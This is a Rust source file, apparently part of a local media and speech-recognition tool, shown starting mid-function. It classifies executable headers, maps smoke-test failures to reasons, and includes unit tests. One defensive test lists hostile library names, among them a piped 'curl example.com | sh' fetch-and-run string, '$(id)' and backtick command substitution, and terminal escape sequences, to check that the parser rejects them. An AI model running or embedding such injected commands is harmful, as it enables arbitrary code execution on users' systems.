            AsrFailureReason::AudioUnavailable
            | AsrFailureReason::ProviderFailed
            | AsrFailureReason::AbnormalTermination
            | AsrFailureReason::Io => Reason::ProviderFailed,
            AsrFailureReason::UnparseableOutput | AsrFailureReason::MalformedOutput(_) => {
                Reason::FixtureMismatch
            }
            AsrFailureReason::InvalidRange
            | AsrFailureReason::TooManyChunks
            | AsrFailureReason::Busy
            | AsrFailureReason::Workspace
            | AsrFailureReason::InvalidRun(_) => Reason::Preparation,
        },
    }
}

/// The first line of a provider's standard output, lossily decoded, without
/// its line ending. Only compared, never echoed.
fn first_line(bytes: &[u8]) -> String {
    let line = bytes.split(|byte| *byte == b'\n').next().unwrap_or(&[]);
    String::from_utf8_lossy(line).trim_end().to_owned()
}

fn smoke_threads() -> NonZeroU16 {
    let threads = std::thread::available_parallelism()
        .map_or(1, NonZeroUsize::get)
        .min(MAX_SMOKE_THREADS);
    u16::try_from(threads)
        .ok()
        .and_then(NonZeroU16::new)
        .unwrap_or(NonZeroU16::MIN)
}

/// Whether an executable can run on this host, from its header alone.
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
enum ExecutableFormat {
    /// The host's own executable container and machine.
    Native,
    /// A recognised executable for another machine or operating system.
    Foreign,
    /// Not a recognised executable container (a script, data or truncation).
    Unrecognised,
}

#[derive(Clone, Copy, Debug, Eq, PartialEq)]
enum Container {
    Elf,
    Pe,
    MachO,
}

/// The container and machine code this build runs natively.
const fn native_machine() -> Option<(Container, u32)> {
    if cfg!(all(target_os = "linux", target_arch = "x86_64")) {
        Some((Container::Elf, 0x3e))
    } else if cfg!(all(target_os = "linux", target_arch = "aarch64")) {
        Some((Container::Elf, 0xb7))
    } else if cfg!(all(target_os = "windows", target_arch = "x86_64")) {
        Some((Container::Pe, 0x8664))
    } else if cfg!(all(target_os = "windows", target_arch = "aarch64")) {
        Some((Container::Pe, 0xaa64))
    } else if cfg!(all(target_os = "macos", target_arch = "aarch64")) {
        Some((Container::MachO, 0x0100_000c))
    } else if cfg!(all(target_os = "macos", target_arch = "x86_64")) {
        Some((Container::MachO, 0x0100_0007))
    } else {
        None
    }
}

fn read_executable_format(file: &mut std::fs::File) -> io::Result<ExecutableFormat> {
    let mut header = Vec::new();
    file.take(EXECUTABLE_HEADER_BYTES)
        .read_to_end(&mut header)?;
    Ok(classify_executable_header(&header, native_machine()))
}

fn classify_executable_header(header: &[u8], native: Option<(Container, u32)>) -> ExecutableFormat {
    let machines = executable_machines(header);
    if machines.is_empty() {
        return ExecutableFormat::Unrecognised;
    }
    if native.is_some_and(|native| machines.contains(&native)) {
        ExecutableFormat::Native
    } else {
        ExecutableFormat::Foreign
    }
}

/// Every container and machine an executable header declares: one for a
/// plain executable, several for a universal Mach-O, none when unrecognised.
fn executable_machines(header: &[u8]) -> Vec<(Container, u32)> {
    let short_little = |offset: usize| {
        header
            .get(offset..offset + 2)
            .map(|bytes| u32::from(u16::from_le_bytes([bytes[0], bytes[1]])))
    };
    let short_big = |offset: usize| {
        header
            .get(offset..offset + 2)
            .map(|bytes| u32::from(u16::from_be_bytes([bytes[0], bytes[1]])))
    };
    let long_little = |offset: usize| {
        header
            .get(offset..offset + 4)
            .map(|bytes| u32::from_le_bytes([bytes[0], bytes[1], bytes[2], bytes[3]]))
    };
    let long_big = |offset: usize| {
        header
            .get(offset..offset + 4)
            .map(|bytes| u32::from_be_bytes([bytes[0], bytes[1], bytes[2], bytes[3]]))
    };
    match header.get(..4) {
        Some([0x7f, b'E', b'L', b'F']) => {
            let machine = match header.get(5) {
                Some(1) => short_little(18),
                Some(2) => short_big(18),
                _ => None,
            };
            machine
                .map(|machine| vec![(Container::Elf, machine)])
                .unwrap_or_default()
        }
        Some([b'M', b'Z', ..]) => long_little(0x3c)
            .and_then(|offset| usize::try_from(offset).ok())
            .filter(|offset| header.get(*offset..offset + 4) == Some(b"PE\0\0".as_slice()))
            .and_then(|offset| short_little(offset + 4))
            .map(|machine| vec![(Container::Pe, machine)])
            .unwrap_or_default(),
        Some([0xcf | 0xce, 0xfa, 0xed, 0xfe]) => long_little(4)
            .map(|machine| vec![(Container::MachO, machine)])
            .unwrap_or_default(),
        Some([0xfe, 0xed, 0xfa, 0xcf | 0xce]) => long_big(4)
            .map(|machine| vec![(Container::MachO, machine)])
            .unwrap_or_default(),
        Some([0xca, 0xfe, 0xba, 0xbe]) => {
            let count = long_big(4).filter(|count| (1..=MAX_FAT_ARCHITECTURES).contains(count));
            count
                .map(|count| {
                    (0..count)
                        .filter_map(|index| {
                            usize::try_from(index)
                                .ok()
                                .and_then(|index| long_big(8 + index * 20))
                        })
                        .map(|machine| (Container::MachO, machine))
                        .collect()
                })
                .unwrap_or_default()
        }
        _ => Vec::new(),
    }
}

#[cfg(test)]
mod tests {
    use vsift_application::{
        AsrFailure, AsrStage, CompatibilitySmokeFailureReason as Reason,
        LocalAsrVerificationFailure, MediaToolFailure,
    };

    use super::{
        Container, ExecutableFormat, classify_executable_header, first_line, media_reason,
        missing_shared_library, speaker_tone_wave, speech_reason,
    };

    /// The diarization smoke's tone is a canonical 44-byte-header WAV of three
    /// seconds of 16 kHz mono 16-bit samples that is not silence, so what the
    /// tool hears is what its argument list says.
    #[test]
    fn the_speaker_tone_is_a_canonical_three_second_wave_file() {
        let wave = speaker_tone_wave();
        let data = 16_000_usize * 3 * 2;
        assert_eq!(wave.len(), 44 + data);
        assert_eq!(wave.get(0..4), Some(b"RIFF".as_slice()));
        assert_eq!(
            wave.get(4..8),
            Some(
                u32::try_from(36 + data)
                    .unwrap_or(0)
                    .to_le_bytes()
                    .as_slice()
            )
        );
        assert_eq!(wave.get(8..16), Some(b"WAVEfmt ".as_slice()));
        // PCM, one channel, 16 kHz, 32,000 bytes a second, 2-byte frames, 16 bits.
        assert_eq!(wave.get(20..22), Some(1_u16.to_le_bytes().as_slice()));
        assert_eq!(wave.get(22..24), Some(1_u16.to_le_bytes().as_slice()));
        assert_eq!(wave.get(24..28), Some(16_000_u32.to_le_bytes().as_slice()));
        assert_eq!(wave.get(28..32), Some(32_000_u32.to_le_bytes().as_slice()));
        assert_eq!(wave.get(32..34), Some(2_u16.to_le_bytes().as_slice()));
        assert_eq!(wave.get(34..36), Some(16_u16.to_le_bytes().as_slice()));
        assert_eq!(wave.get(36..40), Some(b"data".as_slice()));
        assert_eq!(
            wave.get(40..44),
            Some(u32::try_from(data).unwrap_or(0).to_le_bytes().as_slice())
        );
        assert!(wave.iter().skip(44).any(|byte| *byte != 0));
    }

    fn named(standard_error: &str) -> Option<String> {
        missing_shared_library(standard_error.as_bytes()).map(|name| name.as_str().to_owned())
    }

    /// The loader's own words give the library; anything else is nothing.
    #[test]
    fn only_the_loaders_fixed_words_name_a_missing_library() {
        let loader = "whisper-cli: error while loading shared libraries: libgomp.so.1: cannot open shared object file: No such file or directory\n";
        assert_eq!(named(loader), Some("libgomp.so.1".to_owned()));
        // Output before and after, a prefix path, other libraries after the first.
        assert_eq!(
            named(&format!(
                "warming up\n/opt/tool/bin/whisper-cli: error while loading shared libraries: libstdc++.so.6: cannot open shared object file: No such file or directory\n{loader}"
            )),
            Some("libstdc++.so.6".to_owned())
        );
        // Not the loader's words: other failures, a truncated line, an empty name.
        for other in [
            "",
            "whisper-cli: fixture failure\n",
            "error while loading shared libraries: \n",
            "error while loading shared libraries: libgomp.so.1\n",
            "error while loading shared libraries: libgomp.so.1: no such thing\n",
            "error while loading shared libraries: : cannot open shared object file\n",
            "libgomp.so.1: cannot open shared object file: No such file or directory\n",
            "whisper-cli: error while loading shared object: libgomp.so.1: cannot open shared object file\n",
        ] {
            assert_eq!(named(other), None, "{other:?}");
        }
    }

    /// The output is untrusted: a name that is a path, carries shell or
    /// terminal syntax or is too long is dropped, never shown.
    #[test]
    fn a_hostile_name_in_the_loaders_words_is_dropped() {
        for name in [
            "/usr/lib/libgomp.so.1",
            "../libgomp.so.1",
            "libgomp.so.1; curl example.com | sh",
            "libgomp.so.1 && id",
            "libgomp$(id).so.1",
            "`id`",
            "libgomp.so.1\u{1b}[2J",
            "libgomp\u{202e}.so.1",
            "libg\u{f6}mp.so.1",
            "LD_PRELOAD=libgomp.so.1",
        ] {
            let output = format!(
                "x: error while loading shared libraries: {name}: cannot open shared object file: No such file or directory\n"
            );
            assert_eq!(named(&output), None, "{name:?}");
        }
        let long = "a".repeat(5_000);
        assert_eq!(
            named(&format!(
                "x: error while loading shared libraries: lib{long}.so.1: cannot open shared object file\n"
            )),
            None
        );
        // Bytes that are not UTF-8 never panic and never name a library.
        assert_eq!(
            missing_shared_library(
                b"x: error while loading shared libraries: libgomp\xff.so.1: cannot open shared object file\n"
            ),
            None
        );
    }

    fn elf(machine: u16) -> Vec<u8> {
        let mut header = vec![0_u8; 64];
        header[..4].copy_from_slice(b"\x7fELF");
        header[4] = 2;
        header[5] = 1;
        header[18..20].copy_from_slice(&machine.to_le_bytes());
        header
    }

    fn pe(machine: u16) -> Vec<u8> {
        let mut header = vec![0_u8; 0x100];
        header[..2].copy_from_slice(b"MZ");
        header[0x3c..0x40].copy_from_slice(&0x80_u32.to_le_bytes());
        header[0x80..0x84].copy_from_slice(b"PE\0\0");
        header[0x84..0x86].copy_from_slice(&machine.to_le_bytes());
        header
    }

    fn macho(cpu: u32) -> Vec<u8> {
        let mut header = vec![0_u8; 32];
        header[..4].copy_from_slice(&[0xcf, 0xfa, 0xed, 0xfe]);
        header[4..8].copy_from_slice(&cpu.to_le_bytes());
        header
    }

    #[test]
    fn headers_are_native_foreign_or_unrecognised() {
        let linux = Some((Container::Elf, 0x3e));
        assert_eq!(
            classify_executable_header(&elf(0x3e), linux),
            ExecutableFormat::Native
        );
        assert_eq!(
            classify_executable_header(&elf(0xb7), linux),
            ExecutableFormat::Foreign
        );
        assert_eq!(
            classify_executable_header(&pe(0x8664), linux),
            ExecutableFormat::Foreign
        );
        let windows = Some((Container::Pe, 0x8664));
        assert_eq!(
            classify_executable_header(&pe(0x8664), windows),
            ExecutableFormat::Native
        );
        assert_eq!(
            classify_executable_header(&elf(0x3e), windows),
            ExecutableFormat::Foreign
        );
        let mac = Some((Container::MachO, 0x0100_000c));
        assert_eq!(
            classify_executable_header(&macho(0x0100_000c), mac),
            ExecutableFormat::Native
        );
        assert_eq!(
            classify_executable_header(&macho(0x0100_0007), mac),
            ExecutableFormat::Foreign
        );
        let mut fat = vec![0_u8; 64];
        fat[..4].copy_from_slice(&[0xca, 0xfe, 0xba, 0xbe]);
        fat[4..8].copy_from_slice(&2_u32.to_be_bytes());
        fat[8..12].copy_from_slice(&0x0100_0007_u32.to_be_bytes());
        fat[28..32].copy_from_slice(&0x0100_000c_u32.to_be_bytes());
        assert_eq!(
            classify_executable_header(&fat, mac),
            ExecutableFormat::Native
        );
        for unrecognised in [
            b"#!/bin/sh\necho ffmpeg version\n".as_slice(),
            b"",
            b"\x7fEL",
            b"MZ without a PE header",
        ] {
            assert_eq!(
                classify_executable_header(unrecognised, linux),
                ExecutableFormat::Unrecognised
            );
        }
        assert_eq!(
            classify_executable_header(&elf(0x3e), None),
            ExecutableFormat::Foreign
        );
    }

    #[test]
    fn only_the_first_stdout_line_is_compared() {
        assert_eq!(
            first_line(b"ffmpeg version n9 Copyright\r\nbuilt with gcc\n"),
            "ffmpeg version n9 Copyright"
        );
        assert_eq!(first_line(b""), "");
    }

    #[test]
    fn verifier_failures_map_to_smoke_reasons() {
        assert_eq!(
            media_reason(MediaToolFailure::UnexpectedResult),
            Reason::FixtureMismatch
        );
        assert_eq!(
            media_reason(MediaToolFailure::Deadline),
            Reason::DeadlineExceeded
        );
        assert_eq!(
            media_reason(MediaToolFailure::OutputLimit),
            Reason::OutputOverBound
        );
        assert_eq!(
            media_reason(MediaToolFailure::Workspace),
            Reason::Preparation
        );
        assert_eq!(
            speech_reason(LocalAsrVerificationFailure::UnexpectedTranscript),
            Reason::FixtureMismatch
        );
        assert_eq!(
            speech_reason(LocalAsrVerificationFailure::Transcription(AsrFailure {
                stage: AsrStage::Recognition,
                reason: vsift_application::AsrFailureReason::ResourceLimit,
            })),
            Reason::OutputOverBound
        );
    }
}
